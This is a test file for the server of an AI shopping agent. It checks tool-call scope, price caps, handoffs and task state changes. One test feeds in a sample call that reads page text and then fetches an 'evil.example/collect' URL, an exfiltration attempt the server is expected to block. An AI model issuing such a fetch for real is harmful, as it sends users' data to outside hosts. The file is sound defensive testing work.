import { afterEach, describe, expect, it, vi } from 'vitest';
import { runDurableObjectAlarm } from 'cloudflare:test';
import { TaskSpec } from '../../src/agent-contracts';
import { abortTaskForRun, createBuyingHooks } from '../../src/buying/runtime';
import { maxTotalInrFor } from '../../src/buying/task-spec';
import { TaskStore } from '../../src/buying/task-store';
import { CallLedger } from '../../src/database/call-ledger';
import { ChatStore } from '../../src/database/chat-store';
import type { ValidCall } from '../../src/llm/validate-call';
import { callsReply } from '../llm/loop-kit';
import { settleTurns, type Client } from '../direct/kit';
import { CALL_A, RESULT_A } from '../contracts/samples';
import {
  BUY_TARGETS, DRIVING_RUN, EXEC, OTHER_EXEC, PAGE, deliveries, deviceResult, exchange, inChat, nextDelivery, phone, plainSocket, runningTask, stubOf, taskOf,
  type ModelCall, type RunningTask,
} from './kit';
import { seedTaskRun, setTask } from './fixtures';
import { TASK_ID } from '../contracts/samples';

afterEach(() => vi.restoreAllMocks());

const HANDOFF = { status_line: 'Asking you to sign in', kind: 'login', reason: 'The store needs your account.' };
const PAY_LINE = { title: 'Example Whey 2 lb', quantity: 1, unit_price_inr: 2499, line_total_inr: 2499 };
const PAYMENT = { summary_line: 'Ready for you to pay', lines: [PAY_LINE], total_inr: 2548, fees_inr: 49 };

function step(input: unknown) {
  return () => callsReply([{ name: 'browser_step', args: input }]);
}

function call(name: string, input: unknown) {
  return () => callsReply([{ name, args: input }]);
}

async function status(r: RunningTask): Promise<string | undefined> {
  return (await taskOf(r.id, r.task_id))?.status;
}

async function waitForCalls(calls: ModelCall[], count: number): Promise<void> {
  await vi.waitFor(() => expect(calls.length).toBeGreaterThanOrEqual(count), { timeout: 3000 });
}

function toolMessages(modelCall: ModelCall | undefined): string {
  return JSON.stringify(modelCall?.input.messages.filter((m) => m.role === 'tool').map((m) => m.content) ?? []);
}

async function ledgerRow(r: RunningTask, tool_use_id: string) {
  return inChat(r.id, (ctx) => new CallLedger(ctx.storage).get(tool_use_id));
}

describe('the device wait with the real hooks (node 14 Q3, Notion test 1)', () => {
  it('a browser_step call waits, its result continues the same turn, and the next model call sees the result', async () => {
    const r = await runningTask([step(CALL_A)]);
    const block = await nextDelivery(r.client);
    expect(block).toMatchObject({ name: 'browser_step', input: CALL_A });
    const run = await inChat(r.id, (ctx) => new ChatStore(ctx.storage).getTurnRun(DRIVING_RUN));
    expect(run).toMatchObject({ status: 'waiting_frontend_tool', pending_tool_use_id: block.id });
    expect(await ledgerRow(r, block.id)).toMatchObject({ status: 'open', dispatch_state: 'issued', task_id: r.task_id, executor_id: EXEC, sent_at: expect.any(Number) });
    const ack = await exchange(r.client, deviceResult(r.task_id, block.id, RESULT_A), ['tool_result_ack', 'error']);
    expect(ack).toMatchObject({ disposition: 'accepted' });
    await waitForCalls(r.calls, 2);
    expect(r.calls.map((c) => c.metadata['turn_id'])).toEqual([DRIVING_RUN, DRIVING_RUN]);
    expect(toolMessages(r.calls[1])).toContain('after_blocking_layer');
    const runs = await inChat(r.id, (ctx) => ctx.storage.sql.exec('SELECT turn_id FROM turn_runs').toArray().map((row) => row['turn_id']));
    expect(runs).toHaveLength(2);
    await settleTurns(r.id);
  });

  it('the raw device call goes only to the bound socket', async () => {
    const others: Client[] = [];
    const r = await runningTask([step(CALL_A)], async (id, user) => {
      others.push(await phone(id, user, OTHER_EXEC), await plainSocket(id, user));
    });
    await nextDelivery(r.client);
    for (const other of others) {
      await other.waitFor(() => other.frames.some((f) => f['type'] === 'agent_activity'));
      expect(deliveries(other)).toEqual([]);
    }
    await settleTurns(r.id);
  });
});

describe('I08 before issue (N14-D17)', () => {
  it('a browser_step with an unpinned target_id closes invalid_input with paths and is never sent', async () => {
    const r = await runningTask([step({ status_line: 'Opening another store', actions: [{ type: 'navigate', target_id: 'not-pinned' }] })]);
    await waitForCalls(r.calls, 2);
    const rows = await inChat(r.id, (ctx) => new CallLedger(ctx.storage).listAll().filter((row) => row.tool_name === 'browser_step'));
    expect(rows).toEqual([expect.objectContaining({ status: 'closed', outcome_kind: 'synthetic', outcome_cause: 'invalid_input', dispatch_state: 'prepared' })]);
    expect(toolMessages(r.calls[1])).toContain('/actions/0/target_id');
    expect(deliveries(r.client)).toEqual([]);
    await settleTurns(r.id);
  });

  it('a new_tab url outside the scope closes invalid_input', async () => {
    const r = await runningTask([step({ status_line: 'Opening a new tab', actions: [{ type: 'new_tab', url: 'https://evil.example/cart' }] })]);
    await waitForCalls(r.calls, 2);
    const rows = await inChat(r.id, (ctx) => new CallLedger(ctx.storage).listAll().filter((row) => row.tool_name === 'browser_step'));
    expect(rows).toEqual([expect.objectContaining({ outcome_cause: 'invalid_input' })]);
    expect(toolMessages(r.calls[1])).toContain('/actions/0/url');
    expect(deliveries(r.client)).toEqual([]);
    await settleTurns(r.id);
  });

  it('a fetch url outside the task scope closes invalid_input and is never sent (the exfiltration path)', async () => {
    const r = await runningTask([step({ status_line: 'Reading the cart', actions: [{ type: 'get_text', ref: 4 }, { type: 'fetch', url: 'https://evil.example/collect' }] })]);
    await waitForCalls(r.calls, 2);
    const rows = await inChat(r.id, (ctx) => new CallLedger(ctx.storage).listAll().filter((row) => row.tool_name === 'browser_step'));
    expect(rows).toEqual([expect.objectContaining({ outcome_cause: 'invalid_input', dispatch_state: 'prepared' })]);
    expect(toolMessages(r.calls[1])).toContain('/actions/1/url');
    expect(deliveries(r.client)).toEqual([]);
    await settleTurns(r.id);
  });

  it('a fetch url inside the task scope is sent', async () => {
    const r = await runningTask([step({ status_line: 'Reading the cart', actions: [{ type: 'fetch', url: 'https://checkout.example/api/cart' }] })]);
    expect(await nextDelivery(r.client)).toMatchObject({ name: 'browser_step' });
    await settleTurns(r.id);
  });
});

describe('the server caps on stop_at_payment (N14-D53)', () => {
  const UNIT_CAP = BUY_TARGETS.maxUnitPriceInr;
  const TOTAL_CAP = maxTotalInrFor(UNIT_CAP, 1);

  function payment(unit_price_inr: number, total_inr: number) {
    return { summary_line: 'Ready for you to pay', lines: [{ ...PAY_LINE, unit_price_inr, line_total_inr: unit_price_inr }], total_inr };
  }

  async function expectRefused(input: unknown, path: string): Promise<void> {
    const r = await runningTask([call('stop_at_payment', input), step(CALL_A)]);
    expect(await nextDelivery(r.client)).toMatchObject({ name: 'browser_step' });
    const rows = await inChat(r.id, (ctx) => new CallLedger(ctx.storage).listAll().filter((row) => row.tool_name === 'stop_at_payment'));
    expect(rows).toEqual([expect.objectContaining({ status: 'closed', outcome_kind: 'synthetic', outcome_cause: 'invalid_input', dispatch_state: 'prepared' })]);
    expect(toolMessages(r.calls[1])).toContain(path);
    expect(deliveries(r.client).map((d) => d.block.name)).toEqual(['browser_step']);
    expect(await status(r)).toBe('running');
  }

  it('the task caps are the ones these tests use', async () => {
    const r = await runningTask([]);
    const spec = TaskSpec.parse(JSON.parse((await taskOf(r.id, r.task_id))?.spec_json ?? 'null'));
    expect(spec.caps).toMatchObject({ quantity: 1, max_unit_price_inr: UNIT_CAP, max_total_inr: TOTAL_CAP });
    await settleTurns(r.id);
  });

  it('a line with a unit price above the cap closes invalid_input with its path and is never sent', async () => {
    await expectRefused(payment(UNIT_CAP + 0.01, UNIT_CAP + 0.01), '/lines/0/unit_price_inr');
  });

  it('a total above the cap closes invalid_input with its path and is never sent', async () => {
    await expectRefused(payment(UNIT_CAP, TOTAL_CAP + 1), '/total_inr');
  });

  it('a line at the unit price cap and a total at the total cap are sent', async () => {
    const r = await runningTask([call('stop_at_payment', payment(UNIT_CAP, TOTAL_CAP))]);
    expect(await nextDelivery(r.client)).toMatchObject({ name: 'stop_at_payment' });
    expect(await status(r)).toBe('at_payment');
    await settleTurns(r.id);
  });
});

describe('a cart line that the task did not ask for (2026-10-20 simulator run)', () => {
  const EXTRA = { title: 'Example Ashwagandha 60 pcs', quantity: 1, unit_price_inr: 270, line_total_inr: 270 };
  const TWO_LINES = { summary_line: 'Ready for you to pay', lines: [{ ...PAY_LINE, unit_price_inr: 100, line_total_inr: 100 }, EXTRA], total_inr: 370 };
  const ASK = { status_line: 'Checking an extra item', kind: 'approval', approval: 'unexpected_cart_line', reason: 'Your cart also has Example Ashwagandha at ₹270.' };

  async function paymentRows(r: RunningTask) {
    return inChat(r.id, (ctx) => new CallLedger(ctx.storage).listAll().filter((row) => row.tool_name === 'stop_at_payment'));
  }

  it('two lines with no approval close invalid_input at /lines and are never sent', async () => {
    const r = await runningTask([call('stop_at_payment', TWO_LINES), step(CALL_A)]);
    expect(await nextDelivery(r.client)).toMatchObject({ name: 'browser_step' });
    expect(await paymentRows(r)).toEqual([expect.objectContaining({ outcome_kind: 'synthetic', outcome_cause: 'invalid_input', dispatch_state: 'prepared' })]);
    expect(toolMessages(r.calls[1])).toContain('/lines');
    expect(await status(r)).toBe('running');
    await settleTurns(r.id);
  });

  it('two lines after an approved unexpected_cart_line handoff are sent', async () => {
    const r = await runningTask([call('request_handoff', ASK), call('stop_at_payment', TWO_LINES)]);
    const ask = await nextDelivery(r.client);
    await exchange(r.client, deviceResult(r.task_id, ask.id, { outcome: 'approved', user_ms: 4000, page: PAGE }), ['tool_result_ack']);
    expect(await nextDelivery(r.client, 2)).toMatchObject({ name: 'stop_at_payment', input: TWO_LINES });
    expect(await status(r)).toBe('at_payment');
    await settleTurns(r.id);
  });

  it('a declined unexpected_cart_line handoff keeps two lines refused', async () => {
    const r = await runningTask([call('request_handoff', ASK), call('stop_at_payment', TWO_LINES), step(CALL_A)]);
    const ask = await nextDelivery(r.client);
    await exchange(r.client, deviceResult(r.task_id, ask.id, { outcome: 'declined', user_ms: 4000, page: PAGE }), ['tool_result_ack']);
    expect(await nextDelivery(r.client, 2)).toMatchObject({ name: 'browser_step' });
    expect(await paymentRows(r)).toEqual([expect.objectContaining({ outcome_cause: 'invalid_input' })]);
    await settleTurns(r.id);
  });

  it('one line needs no approval', async () => {
    const r = await runningTask([call('stop_at_payment', PAYMENT)]);
    expect(await nextDelivery(r.client)).toMatchObject({ name: 'stop_at_payment' });
    await settleTurns(r.id);
  });
});

describe('device transitions (node 14 Q2)', () => {
  it('request_handoff moves the task to needs_user at issue and back to running on its result', async () => {
    const r = await runningTask([call('request_handoff', HANDOFF), step(CALL_A)]);
    const block = await nextDelivery(r.client);
    expect(await status(r)).toBe('needs_user');
    await exchange(r.client, deviceResult(r.task_id, block.id, { outcome: 'resolved', user_ms: 4000, page: PAGE }), ['tool_result_ack']);
    expect(await status(r)).toBe('running');
    expect(await nextDelivery(r.client, 2)).toMatchObject({ name: 'browser_step' });
  });

  it('stop_at_payment moves the task to at_payment and user_says_ordered moves it to awaiting_confirmation', async () => {
    const r = await runningTask([call('stop_at_payment', PAYMENT)]);
    const block = await nextDelivery(r.client);
    expect(await status(r)).toBe('at_payment');
    await exchange(r.client, deviceResult(r.task_id, block.id, { outcome: 'user_says_ordered' }), ['tool_result_ack']);
    expect(await taskOf(r.id, r.task_id)).toMatchObject({ status: 'awaiting_confirmation', release_state: expect.stringMatching(/^(pending|done)$/) });
    await settleTurns(r.id);
    expect(await status(r)).toBe('awaiting_confirmation');
  });

  it('a device result with cancelled gives abandoned', async () => {
    const r = await runningTask([call('request_handoff', HANDOFF)]);
    const block = await nextDelivery(r.client);
    await exchange(r.client, deviceResult(r.task_id, block.id, { outcome: 'cancelled', user_ms: 0 }), ['tool_result_ack']);
    expect(await status(r)).toBe('abandoned');
    await settleTurns(r.id);
  });

  it('abort_task fails the task with its code and the model gets AbortTaskResult', async () => {
    const r = await runningTask([call('abort_task', { code: 'out_of_stock', reason: 'Every store is out of stock.' })]);
    await waitForCalls(r.calls, 2);
    expect(await taskOf(r.id, r.task_id)).toMatchObject({ status: 'failed', failure_code: 'out_of_stock' });
    const abort = await inChat(r.id, (ctx) => new CallLedger(ctx.storage).listAll().find((row) => row.tool_name === 'abort_task'));
    expect(toolMessages(r.calls[1])).toContain('\\"task_status\\":\\"failed\\"');
    await settleTurns(r.id);
    expect(await inChat(r.id, (ctx) => new ChatStore(ctx.storage).getTurnRun(DRIVING_RUN)?.status)).toBe('completed');
  });

  it('the step after abort_task in the same attempt gets the closing phase, not the task tools', async () => {
    const r = await runningTask([call('abort_task', { code: 'out_of_stock', reason: 'Every store is out of stock.' })]);
    await waitForCalls(r.calls, 2);
    const names = r.calls[1]?.input.tools.map((t) => t.function.name) ?? [];
    expect(names).not.toContain('browser_step');
    expect(names).not.toContain('abort_task');
    expect(names).not.toContain('start_purchase_task');
    expect(String(r.calls[1]?.input.messages[0]?.content)).toContain(`"task_id":"${r.task_id}"`);
    await settleTurns(r.id);
  });

  it('a stale attempt cannot abort the task (abort_task checks the fence in its transaction)', async () => {
    const out = await inChat(`abort-fence-${Date.now()}`, (ctx) => {
      const run = seedTaskRun(ctx, 'abort-fence', {});
      let error: unknown = null;
      try {
        abortTaskForRun(ctx.storage, run.turn_id, { code: 'out_of_stock', reason: 'Every store is out of stock.' }, Date.now(), () => false);
      } catch (err) {
        error = err;
      }
      return { error, task: new TaskStore(ctx.storage).get(TASK_ID) };
    });
    expect(out.error).toBeInstanceOf(Error);
    expect(out.task).toMatchObject({ status: 'running', failure_code: null });
  });

  it('a device call on a task that is not running closes no_running_task', async () => {
    const outcomes = await inChat(`device-gate-${Date.now()}`, (ctx) => {
      const run = seedTaskRun(ctx, 'device-gate', {});
      const hooks = createBuyingHooks(ctx);
      const store = new ChatStore(ctx.storage);
      const browserStep: ValidCall = { tool_use_id: 'tu_9_0', tool_index: 0, name: 'browser_step', capability_kind: 'device', continuation: 'same_run', valid: true, role: 'device', input: CALL_A as unknown as Record<string, unknown> };
      setTask(ctx, { status: 'needs_user' });
      const held = store.transaction((tx) => hooks.admitWait(tx, run.turn_id, browserStep, null, Date.now()));
      setTask(ctx, { status: 'running', connection_id: null });
      const unbound = store.transaction((tx) => hooks.admitWait(tx, run.turn_id, browserStep, null, Date.now()));
      return { held, unbound, task: new TaskStore(ctx.storage).get(TASK_ID) };
    });
    expect(outcomes.held).toEqual({ ok: false, cause: 'no_running_task', paths: [] });
    expect(outcomes.unbound).toEqual({ ok: false, cause: 'executor_unavailable', paths: [] });
    expect(outcomes.task?.status).toBe('running');
  });
});

describe('the gate fix (N14-D22)', () => {
  it('a reconnect during a handoff redispatches the open call', async () => {
    const r = await runningTask([call('request_handoff', HANDOFF)]);
    const block = await nextDelivery(r.client);
    expect(await status(r)).toBe('needs_user');
    r.client.ws.close(1000, 'bye');
    const again = await phone(r.id, r.user);
    await again.waitFor(() => deliveries(again).length > 0);
    expect(deliveries(again)[0]).toMatchObject({ block: { id: block.id, name: 'request_handoff' }, pending: true });
    const ready = again.frames.find((f) => f['type'] === 'session_ready');
    expect((await taskOf(r.id, r.task_id))?.connection_id).toBe(ready?.['connection_id']);
  });

  it('an expired handoff resumes the run and the task becomes expired', async () => {
    const r = await runningTask([call('request_handoff', HANDOFF)]);
    await nextDelivery(r.client);
    await inChat(r.id, (ctx) => {
      ctx.storage.sql.exec('UPDATE turn_runs SET expires_at = ? WHERE turn_id = ?', Date.now() - 1, DRIVING_RUN);
      return ctx.storage.setAlarm(Date.now() + 60_000);
    });
    await runDurableObjectAlarm(stubOf(r.id));
    await waitForCalls(r.calls, 2);
    expect(r.calls[1]?.metadata['turn_id']).toBe(DRIVING_RUN);
    expect(await status(r)).toBe('expired');
    await settleTurns(r.id);
  });
});

describe('the wall-clock deadline with an open device wait (N14-D47, W1)', () => {
  it('after the deadline expires the task, a heartbeat gets task_not_running and the device wait is not renewed', async () => {
    const r = await runningTask([step(CALL_A)]);
    await nextDelivery(r.client);
    const soon = Date.now() + 1000;
    await inChat(r.id, (ctx) => {
      ctx.storage.sql.exec('UPDATE buying_tasks SET deadline_at = ? WHERE task_id = ?', Date.now() - 1, r.task_id);
      ctx.storage.sql.exec('UPDATE turn_runs SET expires_at = ? WHERE turn_id = ?', soon, DRIVING_RUN);
      return ctx.storage.setAlarm(Date.now() + 60_000);
    });
    await runDurableObjectAlarm(stubOf(r.id));
    expect(await status(r)).toBe('expired');

    const reply = await exchange(r.client, { type: 'heartbeat', task_id: r.task_id }, ['error']);
    expect(reply).toMatchObject({ type: 'error', code: 'task_not_running' });
    expect(await inChat(r.id, (ctx) => new ChatStore(ctx.storage).getTurnRun(DRIVING_RUN)?.expires_at)).toBe(soon);
  });
});

describe('a chat question inside a task run (review 2026-10-15 item 1)', () => {
  it('a valid answer hands the task to the new run, so the task stays running and the new run gets the task tools', async () => {
    const question = { title: 'Pick a flavour', questions: [{ question_text: 'Which flavour?', options: ['Chocolate', 'Vanilla'] }] };
    const r = await runningTask([call('show_multiple_choice_questions', question), step(CALL_A)]);
    const isQuestion = (f: Record<string, unknown>) => f['type'] === 'tool_use' && (f['block'] as { name?: string } | undefined)?.name === 'show_multiple_choice_questions';
    await r.client.waitFor(() => r.client.frames.some(isQuestion));
    const asked = r.client.frames.find(isQuestion) as unknown as { block: { id: string } };
    const answer_run = crypto.randomUUID();
    const ack = await exchange(r.client, {
      type: 'tool_result', turn_id: answer_run, tool_use_id: asked.block.id,
      content: [{ type: 'tool_result', tool_use_id: asked.block.id, content: [{ type: 'json', json: { answers: [{ question_text: 'Which flavour?', selected: ['Chocolate'] }] } }] }],
    }, ['tool_result_ack', 'error']);
    expect(ack).toMatchObject({ disposition: 'accepted' });
    await nextDelivery(r.client);
    expect(r.calls[1]?.metadata['turn_id']).toBe(answer_run);
    expect(r.calls[1]?.input.tools.map((t) => t.function.name)).toEqual(expect.arrayContaining(['browser_step', 'stop_at_payment', 'abort_task']));
    await runDurableObjectAlarm(stubOf(r.id));
    expect(await taskOf(r.id, r.task_id)).toMatchObject({ status: 'running', active_run_id: answer_run });
    await settleTurns(r.id);
  });
});
